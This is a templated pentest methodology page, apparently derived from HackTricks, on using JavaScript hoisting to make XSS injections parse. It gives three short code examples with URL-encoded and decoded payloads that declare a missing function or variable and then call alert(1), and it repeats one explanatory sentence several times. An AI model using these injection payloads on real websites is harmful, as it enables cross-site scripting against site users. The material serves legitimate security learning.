# JS Hoisting

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A66336901946B45D`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/xss-cross-site-scripting/js-hoisting.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xss-cross-site-scripting/js-hoisting.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

## Concept

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

## Objective

Reproduce the documented solution for JS Hoisting and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Scenarios
- Scenarios (command 2)
- Scenarios (command 3)

## Phases

### analysis: Scenarios

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

```javascript
// The function vulnerableFunction is not defined
vulnerableFunction('test', ''); 
// You can define it in your injection to execute JS
//Payload1: param='-alert(1)-'')%3b+function+vulnerableFunction(a,b){return+1}%3b
'-alert(1)-''); function vulnerableFunction(a,b){return 1};

//Payload2: param=test')%3bfunction+vulnerableFunction(a,b){return+1}%3balert(1)
test'); function vulnerableFunction(a,b){ return 1 };alert(1)
```

### analysis: Scenarios (command 2)

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

```javascript
// If a variable is not defined, you could define it in the injection
// In the following example var a is not defined
function myFunction(a,b){
    return 1
};
myFunction(a, '')

//Payload: param=test')%3b+var+a+%3d+1%3b+alert(1)%3b
test'); var a = 1; alert(1);
```

### analysis: Scenarios (command 3)

Therefore if you have scenarios where you can Inject JS code after an undeclared object is used, you could fix the syntax by declaring it (so your code gets executed instead of throwing an error):

```javascript
// If an undeclared class is used, you cannot declare it AFTER being used
var variable = new unexploitableClass();

// But you can actually declare it as a function, being able to fix the syntax with something like:
function unexploitableClass() {
    return 1;
}
alert(1);
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/xss-cross-site-scripting/js-hoisting.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xss-cross-site-scripting/js-hoisting.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
